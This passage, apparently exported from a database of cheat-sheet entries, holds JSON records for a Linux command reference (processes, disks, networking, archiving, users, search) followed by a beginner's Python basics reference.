    "value": "chgrp group file.txt      # Change group ownership of a file",
    "before_description": "chgrp – Change group ownership.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:13:04.994Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:13:04.994Z"
    }
  },
  {
    "_id": {
      "$oid": "673abee0d9565b3898e302f4"
    },
    "type": "command",
    "asc_index": 14,
    "title": "3. Process Management",
    "value": "ps       # Show current processes for the user\nps aux   # Show all processes (user and system-wide)\nps -ef   # Show detailed process information (full format)",
    "before_description": "ps – Show current processes.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:13:20.240Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:13:20.240Z"
    }
  },
  {
    "_id": {
      "$oid": "673abef2d9565b3898e302f5"
    },
    "type": "command",
    "asc_index": 15,
    "title": "",
    "value": "top       # Start top command to show system resource usage",
    "before_description": "top – Show system resource usage and process list (interactive).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:13:38.146Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:13:38.146Z"
    }
  },
  {
    "_id": {
      "$oid": "673abefcd9565b3898e302f6"
    },
    "type": "command",
    "asc_index": 16,
    "title": "",
    "value": "htop      # Interactive process viewer with better UI",
    "before_description": "htop – Enhanced version of top (requires installation).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:13:48.344Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:13:48.344Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf08d9565b3898e302f7"
    },
    "type": "command",
    "asc_index": 17,
    "title": "",
    "value": "kill PID       # Terminate a process by its PID\nkill -9 PID    # Forcefully kill a process (SIGKILL)",
    "before_description": "kill – Kill a process by PID.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:14:00.143Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:14:00.143Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf14d9565b3898e302f8"
    },
    "type": "command",
    "asc_index": 18,
    "title": "",
    "value": "killall process_name   # Kill all processes by name",
    "before_description": "killall – Kill processes by name.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:14:12.904Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:14:12.904Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf20d9565b3898e302f9"
    },
    "type": "command",
    "asc_index": 19,
    "title": "",
    "value": "bg %1   # Resume job 1 in the background",
    "before_description": "bg – Resume a job in the background.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:14:24.223Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:14:24.223Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf2bd9565b3898e302fa"
    },
    "type": "command",
    "asc_index": 20,
    "title": "",
    "value": "fg %1   # Bring job 1 to the foreground",
    "before_description": "fg – Bring a job to the foreground.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:14:35.358Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:14:35.358Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf3ed9565b3898e302fb"
    },
    "type": "code",
    "asc_index": 21,
    "title": "4. Disk Usage",
    "value": "df          # Display free disk space for mounted filesystems\ndf -h       # Human-readable format (GB, MB)",
    "before_description": "df – Show disk space usage.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:14:54.518Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:14:54.518Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf47d9565b3898e302fc"
    },
    "type": "code",
    "asc_index": 22,
    "title": "",
    "value": "du -sh /path/to/dir  # Show total size of directory\ndu -ah /path/to/dir  # Show size of all files and directories",
    "before_description": "du – Show disk usage of files and directories.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:15:03.934Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:15:03.934Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf51d9565b3898e302fd"
    },
    "type": "code",
    "asc_index": 23,
    "title": "",
    "value": "mount         # Show all mounted filesystems\nmount /dev/sdX /mnt  # Mount a filesystem to a directory",
    "before_description": "mount – Mount a filesystem or view mounted filesystems.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:15:13.356Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:15:13.356Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf5dd9565b3898e302fe"
    },
    "type": "command",
    "asc_index": 24,
    "title": "",
    "value": "umount /mnt    # Unmount the filesystem mounted at /mnt",
    "before_description": "umount – Unmount a filesystem.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:15:25.762Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:15:25.762Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf74d9565b3898e302ff"
    },
    "type": "command",
    "asc_index": 25,
    "title": "5. Network Commands",
    "value": "ping google.com   # Ping a remote host\nping -c 4 google.com # Ping 4 times and stop",
    "before_description": "ping – Check network connectivity.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:15:48.623Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:15:48.623Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf84d9565b3898e30300"
    },
    "type": "command",
    "asc_index": 26,
    "title": "",
    "value": "ifconfig     # Show all network interfaces and their details",
    "before_description": "ifconfig – Show network interface configuration (deprecated, use ip).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:16:04.053Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:16:04.053Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf8ed9565b3898e30301"
    },
    "type": "command",
    "asc_index": 27,
    "title": "",
    "value": "ip a         # Show all network interfaces\nip addr show # Show detailed network interface information",
    "before_description": "ip – Show or configure network interfaces (modern alternative to ifconfig).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:16:14.890Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:16:14.890Z"
    }
  },
  {
    "_id": {
      "$oid": "673abf9ad9565b3898e30302"
    },
    "type": "command",
    "asc_index": 28,
    "title": "",
    "value": "netstat -tuln   # Show listening ports and active connections",
    "before_description": "netstat – Network statistics and connections.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:16:26.170Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:16:26.170Z"
    }
  },
  {
    "_id": {
      "$oid": "673abfa6d9565b3898e30303"
    },
    "type": "command",
    "asc_index": 29,
    "title": "",
    "value": "ss -tuln     # Show listening ports and active connections",
    "before_description": "ss – Utility to investigate sockets (modern replacement for netstat).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:16:38.016Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:16:38.016Z"
    }
  },
  {
    "_id": {
      "$oid": "673abfb0d9565b3898e30304"
    },
    "type": "command",
    "asc_index": 30,
    "title": "",
    "value": "scp file.txt user@remote:/path/to/destination  # Copy file to remote server\nscp user@remote:/path/to/file.txt /local/path   # Copy file from remote server",
    "before_description": "scp – Securely copy files between hosts.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:16:48.164Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:16:52.010Z"
    }
  },
  {
    "_id": {
      "$oid": "673abfc6d9565b3898e30305"
    },
    "type": "command",
    "asc_index": 31,
    "title": "",
    "value": "ssh user@remote_host   # SSH into a remote host",
    "before_description": "ssh – Securely connect to a remote server.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:17:10.184Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:17:10.184Z"
    }
  },
  {
    "_id": {
      "$oid": "673abfd6d9565b3898e30306"
    },
    "type": "command",
    "asc_index": 32,
    "title": "",
    "value": "wget http://example.com/file.zip  # Download a file",
    "before_description": "wget – Download files from the web.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:17:26.060Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:17:26.060Z"
    }
  },
  {
    "_id": {
      "$oid": "673abfe2d9565b3898e30307"
    },
    "type": "command",
    "asc_index": 33,
    "title": "",
    "value": "curl -O http://example.com/file.zip  # Download a file with curl",
    "before_description": "curl – Transfer data from or to a server.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:17:38.695Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:17:38.695Z"
    }
  },
  {
    "_id": {
      "$oid": "673abff5d9565b3898e30308"
    },
    "type": "command",
    "asc_index": 34,
    "title": "6. File Compression and Archiving",
    "value": "tar -cvf archive.tar file1 file2    # Create a tar archive\ntar -xvf archive.tar               # Extract a tar archive\ntar -cvzf archive.tar.gz files     # Create a gzipped tar archive\ntar -xvzf archive.tar.gz           # Extract a gzipped tar archive",
    "before_description": "tar – Archive files.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:17:57.492Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:17:57.492Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac001d9565b3898e30309"
    },
    "type": "command",
    "asc_index": 35,
    "title": "",
    "value": "gzip file.txt    # Compress file.txt into file.txt.gz\ngunzip file.txt.gz # Decompress file.txt.gz",
    "before_description": "gzip – Compress files using gzip.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:18:09.661Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:18:09.661Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac00ed9565b3898e3030a"
    },
    "type": "command",
    "asc_index": 36,
    "title": "",
    "value": "zip archive.zip file1 file2    # Create a zip archive\nunzip archive.zip              # Extract a zip archive",
    "before_description": "zip – Create a ZIP archive.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:18:22.471Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:18:22.471Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac01ed9565b3898e3030b"
    },
    "type": "code",
    "asc_index": 37,
    "title": "7. System Information",
    "value": "uname -a     # Show all system information (kernel, OS, etc.)\nuname -r     # Show kernel version",
    "before_description": "uname – Show system information.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:18:38.071Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:18:38.071Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac030d9565b3898e3030c"
    },
    "type": "command",
    "asc_index": 38,
    "title": "",
    "value": "uptime       # Show system uptime",
    "before_description": "uptime – Show how long the system has been running.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:18:56.158Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:18:56.158Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac03bd9565b3898e3030d"
    },
    "type": "command",
    "asc_index": 39,
    "title": "",
    "value": "dmesg         # Show the kernel ring buffer messages",
    "before_description": "dmesg – Show kernel ring buffer messages (system startup logs).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:19:07.573Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:19:07.573Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac046d9565b3898e3030e"
    },
    "type": "command",
    "asc_index": 40,
    "title": "",
    "value": "free -h      # Show memory usage in human-readable format",
    "before_description": "free – Show memory usage.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:19:18.627Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:19:18.627Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac052d9565b3898e3030f"
    },
    "type": "command",
    "asc_index": 41,
    "title": "",
    "value": "top          # Interactive process viewer",
    "before_description": "top – View system resource usage (CPU, memory, processes).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:19:30.133Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:19:30.133Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac05fd9565b3898e30310"
    },
    "type": "command",
    "asc_index": 42,
    "title": "",
    "value": "vmstat       # Show system performance statistics",
    "before_description": "vmstat – Report system performance (memory, processes, CPU).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:19:43.064Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:19:43.064Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac06dd9565b3898e30311"
    },
    "type": "code",
    "asc_index": 43,
    "title": "8. User Management",
    "value": "whoami       # Show the current logged-in user",
    "before_description": "whoami – Show current logged-in user.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:19:57.714Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:19:57.714Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac077d9565b3898e30312"
    },
    "type": "code",
    "asc_index": 44,
    "title": "",
    "value": "sudo adduser username  # Create a new user",
    "before_description": "adduser – Add a new user.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:20:07.169Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:20:07.169Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac085d9565b3898e30313"
    },
    "type": "command",
    "asc_index": 45,
    "title": "",
    "value": "sudo passwd username    # Change password for a user",
    "before_description": "passwd – Change user password.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:20:21.475Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:20:21.475Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac090d9565b3898e30314"
    },
    "type": "command",
    "asc_index": 46,
    "title": "",
    "value": "sudo userdel username   # Delete a user",
    "before_description": "userdel – Delete a user.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:20:32.108Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:20:32.108Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac09ad9565b3898e30315"
    },
    "type": "command",
    "asc_index": 47,
    "title": "",
    "value": "sudo groupadd groupname  # Create a new group",
    "before_description": "groupadd – Add a new group.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:20:42.265Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:20:42.265Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac0a3d9565b3898e30316"
    },
    "type": "command",
    "asc_index": 48,
    "title": "",
    "value": "groups username  # Show groups for a user",
    "before_description": "groups – Show the groups a user belongs to.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:20:51.308Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:20:55.561Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac0b8d9565b3898e30317"
    },
    "type": "command",
    "asc_index": 49,
    "title": "9. Searching Files and Content",
    "value": "grep \"search_term\" file.txt    # Search for 'search_term' in file.txt\ngrep -r \"search_term\" /dir     # Search recursively in a directory",
    "before_description": "grep – Search for text in files.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:21:12.806Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:21:12.806Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac0c5d9565b3898e30318"
    },
    "type": "command",
    "asc_index": 50,
    "title": "",
    "value": "which python    # Show path of the python executable",
    "before_description": "which – Show the path of an executable.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:21:25.786Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:21:25.786Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac0d7d9565b3898e30319"
    },
    "type": "command",
    "asc_index": 51,
    "title": "",
    "value": "find /path -name \"filename\"   # Find files by name\nfind /path -type f -name \"*.txt\"  # Find .txt files",
    "before_description": "find – Search for files and directories.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:21:43.001Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:21:43.001Z"
    }
  },
  {
    "_id": {
      "$oid": "673ac110d9565b3898e3031a"
    },
    "type": "text",
    "asc_index": 52,
    "title": "",
    "value": "This cheat sheet covers many of the most frequently used commands in Linux, but there’s always more to explore! \nLet me know if you need help with any specific command or additional topics. aungkyawnyut2004@gmail.com",
    "before_description": "",
    "after_description": "Happy Codding ;)",
    "createdAt": {
      "$date": "2024-11-18T04:22:40.466Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:22:41.075Z"
    }
  },
  {
    "_id": {
      "$oid": "673af64bd9565b3898e3031b"
    },
    "type": "code",
    "asc_index": 0,
    "title": "1. Python Basics",
    "value": "print(\"Hello, world!\")",
    "before_description": "1.1. Print and Input\n\nprint() – Output to the console.",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-18T08:09:47.123Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:09:47.123Z"
    }
  },
  {
    "_id": {
      "$oid": "673af654d9565b3898e3031c"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "name = input(\"Enter your name: \")  # Takes user input",
    "before_description": "input() – Get user input.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:09:56.525Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:09:56.525Z"
    }
  },
  {
    "_id": {
      "$oid": "673af6bfd9565b3898e3031d"
    },
    "type": "code",
    "asc_index": 2,
    "title": "",
    "value": "myString = \"Hello, Python!\"",
    "before_description": "1.2. Variables and Data Types\n\nString – Text data.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:11:43.066Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:11:43.066Z"
    }
  },
  {
    "_id": {
      "$oid": "673af6c6d9565b3898e3031e"
    },
    "type": "code",
    "asc_index": 3,
    "title": "",
    "value": "myInt = 42",
    "before_description": "Integer – Whole number.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:11:50.748Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:11:50.748Z"
    }
  },
  {
    "_id": {
      "$oid": "673af6cdd9565b3898e3031f"
    },
    "type": "code",
    "asc_index": 4,
    "title": "",
    "value": "myFloat = 3.14",
    "before_description": "Float – Decimal number.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:11:57.928Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:11:57.928Z"
    }
  },
  {
    "_id": {
      "$oid": "673af6d6d9565b3898e30320"
    },
    "type": "code",
    "asc_index": 5,
    "title": "",
    "value": "isActive = True",
    "before_description": "Boolean – True or False value.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:12:05.999Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:12:05.999Z"
    }
  },
  {
    "_id": {
      "$oid": "673af6e1d9565b3898e30321"
    },
    "type": "code",
    "asc_index": 6,
    "title": "",
    "value": "# This is a comment",
    "before_description": "1.3. Comments\n\nSingle-line comment:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:12:17.736Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:12:17.736Z"
    }
  },
  {
    "_id": {
      "$oid": "673af6e9d9565b3898e30322"
    },
    "type": "code",
    "asc_index": 7,
    "title": "",
    "value": "'''This is a\nmulti-line comment'''",
    "before_description": "Multi-line comment (using triple quotes):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:12:25.723Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:12:25.723Z"
    }
  },
  {
    "_id": {
      "$oid": "673af6f7d9565b3898e30323"
    },
    "type": "code",
    "asc_index": 8,
    "title": "2. Data Structures",
    "value": "myList = [1, 2, 3, 4, 5]",
    "before_description": "2.1. Lists\n\nCreate a list:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:12:39.307Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:12:39.307Z"
    }
  },
  {
    "_id": {
      "$oid": "673af6fed9565b3898e30324"
    },
    "type": "code",
    "asc_index": 9,
    "title": "",
    "value": "print(myList[0])  # Access first element (index 0)",
    "before_description": "Access list items:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:12:46.797Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:12:46.797Z"
    }
  },
  {
    "_id": {
      "$oid": "673af706d9565b3898e30325"
    },
    "type": "code",
    "asc_index": 10,
    "title": "",
    "value": "myList.append(6)  # Add 6 to the list",
    "before_description": "Add an item:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:12:54.165Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:12:54.165Z"
    }
  },
  {
    "_id": {
      "$oid": "673af70cd9565b3898e30326"
    },
    "type": "code",
    "asc_index": 11,
    "title": "",
    "value": "myList.remove(3)  # Remove the first occurrence of 3",
    "before_description": "Remove an item:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:13:00.977Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:13:00.977Z"
    }
  },
  {
    "_id": {
      "$oid": "673af718d9565b3898e30327"
    },
    "type": "code",
    "asc_index": 12,
    "title": "",
    "value": "subList = myList[1:4]  # Get items from index 1 to 3",
    "before_description": "Slice a list:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:13:12.072Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:13:12.072Z"
    }
  },
  {
    "_id": {
      "$oid": "673af725d9565b3898e30328"
    },
    "type": "code",
    "asc_index": 13,
    "title": "",
    "value": "myTuple = (1, 2, 3)",
    "before_description": "2.2. Tuples\n\nCreate a tuple:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:13:25.060Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:13:25.060Z"
    }
  },
  {
    "_id": {
      "$oid": "673af72cd9565b3898e30329"
    },
    "type": "code",
    "asc_index": 14,
    "title": "",
    "value": "print(myTuple[0])  # Access first item",
    "before_description": "Access tuple items:",
    "after_description": "Tuples are immutable – Cannot change values once created.",
    "createdAt": {
      "$date": "2024-11-18T08:13:32.134Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:13:41.810Z"
    }
  },
  {
    "_id": {
      "$oid": "673af745d9565b3898e3032a"
    },
    "type": "code",
    "asc_index": 15,
    "title": "",
    "value": "myDict = {\"name\": \"John\", \"age\": 25}",
    "before_description": "2.3. Dictionaries\n\nCreate a dictionary:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:13:57.756Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:13:57.756Z"
    }
  },
  {
    "_id": {
      "$oid": "673af74ed9565b3898e3032b"
    },
    "type": "code",
    "asc_index": 16,
    "title": "",
    "value": "print(myDict[\"name\"])  # Access value for 'name'",
    "before_description": "Access dictionary items:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:14:06.225Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:14:06.225Z"
    }
  },
  {
    "_id": {
      "$oid": "673af755d9565b3898e3032c"
    },
    "type": "code",
    "asc_index": 17,
    "title": "",
    "value": "myDict[\"city\"] = \"New York\"",
    "before_description": "Add or update a key-value pair:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:14:13.992Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:14:13.992Z"
    }
  },
  {
    "_id": {
      "$oid": "673af75dd9565b3898e3032d"
    },
    "type": "code",
    "asc_index": 18,
    "title": "",
    "value": "del myDict[\"age\"]",
    "before_description": "Delete a key-value pair:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:14:21.790Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:14:21.790Z"
    }
  },
  {
    "_id": {
      "$oid": "673af76ad9565b3898e3032e"
    },
    "type": "code",
    "asc_index": 19,
    "title": "",
    "value": "mySet = {1, 2, 3, 4}",
    "before_description": "2.4. Sets\n\nCreate a set:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:14:34.239Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:14:34.239Z"
    }
  },
  {
    "_id": {
      "$oid": "673af770d9565b3898e3032f"
    },
    "type": "code",
    "asc_index": 20,
    "title": "",
    "value": "mySet.add(5)",
    "before_description": "Add an item:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:14:40.728Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:14:40.728Z"
    }
  },
  {
    "_id": {
      "$oid": "673af777d9565b3898e30330"
    },
    "type": "code",
    "asc_index": 21,
    "title": "",
    "value": "mySet.remove(3)",
    "before_description": "Remove an item:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:14:47.836Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:14:47.836Z"
    }
  },
  {
    "_id": {
      "$oid": "673af785d9565b3898e30331"
    },
    "type": "code",
    "asc_index": 22,
    "title": "3. Conditionals and Loops",
    "value": "if x > 10:\n    print(\"x is greater than 10\")",
    "before_description": "3.1. If, Elif, Else\n\nIf statements:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:15:01.594Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:15:01.594Z"
    }
  },
  {
    "_id": {
      "$oid": "673af78dd9565b3898e30332"
    },
    "type": "code",
    "asc_index": 23,
    "title": "",
    "value": "if x > 10:\n    print(\"x is greater than 10\")\nelif x == 10:\n    print(\"x is equal to 10\")\nelse:\n    print(\"x is less than 10\")",
    "before_description": "Elif and Else:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:15:09.828Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:15:09.828Z"
    }
  },
  {
    "_id": {
      "$oid": "673af799d9565b3898e30333"
    },
    "type": "code",
    "asc_index": 24,
    "title": "",
    "value": "for i in range(5):  # From 0 to 4\n    print(i)",
    "before_description": "3.2. For Loop\n\nIterate over a range:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:15:21.591Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:15:21.591Z"
    }
  },
  {
    "_id": {
      "$oid": "673af7a1d9565b3898e30334"
    },
    "type": "code",
    "asc_index": 25,
    "title": "",
    "value": "myList = [\"apple\", \"banana\", \"cherry\"]\nfor fruit in myList:\n    print(fruit)",
    "before_description": "Iterate over a list:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:15:29.361Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:15:29.361Z"
    }
  },
  {
    "_id": {
      "$oid": "673af7acd9565b3898e30335"
    },
    "type": "code",
    "asc_index": 26,
    "title": "",
    "value": "count = 0\nwhile count < 5:\n    print(count)\n    count += 1",
    "before_description": "3.3. While Loop\n\nWhile loop example:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:15:40.059Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:15:40.059Z"
    }
  },
  {
    "_id": {
      "$oid": "673af7c4d9565b3898e30336"
    },
    "type": "code",
    "asc_index": 27,
    "title": "",
    "value": "for i in range(5):\n    if i == 3:\n        break\n    print(i)",
    "before_description": "3.4. Break, Continue, and Pass\n\nbreak – Exit the loop.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:16:04.786Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:16:04.786Z"
    }
  },
  {
    "_id": {
      "$oid": "673af7cbd9565b3898e30337"
    },
    "type": "code",
    "asc_index": 28,
    "title": "",
    "value": "for i in range(5):\n    if i == 3:\n        continue\n    print(i)",
    "before_description": "continue – Skip the current iteration.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:16:11.301Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:16:11.301Z"
    }
  },
  {
    "_id": {
      "$oid": "673af7d3d9565b3898e30338"
    },
    "type": "code",
    "asc_index": 29,
    "title": "",
    "value": "for i in range(5):\n    if i == 3:\n        pass  # Do nothing\n    print(i)",
    "before_description": "pass – Do nothing, used as a placeholder.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:16:19.776Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:16:19.776Z"
    }
  },
  {
    "_id": {
      "$oid": "673af7ded9565b3898e30339"
    },
    "type": "code",
    "asc_index": 30,
    "title": "4. Functions",
    "value": "def greet(name):\n    print(\"Hello, \" + name)",
    "before_description": "4.1. Define a Function\n\n    Basic function definition:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:16:30.193Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:17:00.241Z"
    }
  },
  {
    "_id": {
      "$oid": "673af807d9565b3898e3033a"
    },
    "type": "code",
    "asc_index": 31,
    "title": "",
    "value": "def add(a, b):\n    return a + b",
    "before_description": "Function with return value:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:17:11.468Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:17:11.468Z"
    }
  },
  {
    "_id": {
      "$oid": "673af819d9565b3898e3033b"
    },
    "type": "code",
    "asc_index": 32,
    "title": "",
    "value": "add = lambda a, b: a + b\nprint(add(2, 3))  # Output: 5",
    "before_description": "4.2. Lambda Functions\n\nLambda function (anonymous function):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:17:29.384Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:17:29.384Z"
    }
  },
  {
    "_id": {
      "$oid": "673af827d9565b3898e3033c"
    },
    "type": "code",
    "asc_index": 33,
    "title": "",
    "value": "def greet(name=\"Guest\"):\n    print(\"Hello, \" + name)\ngreet()           # Output: Hello, Guest\ngreet(\"Alice\")    # Output: Hello, Alice",
    "before_description": "4.3. Default Argument Values\n\nFunction with default argument:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T08:17:43.922Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T08:17:43.922Z"
    }
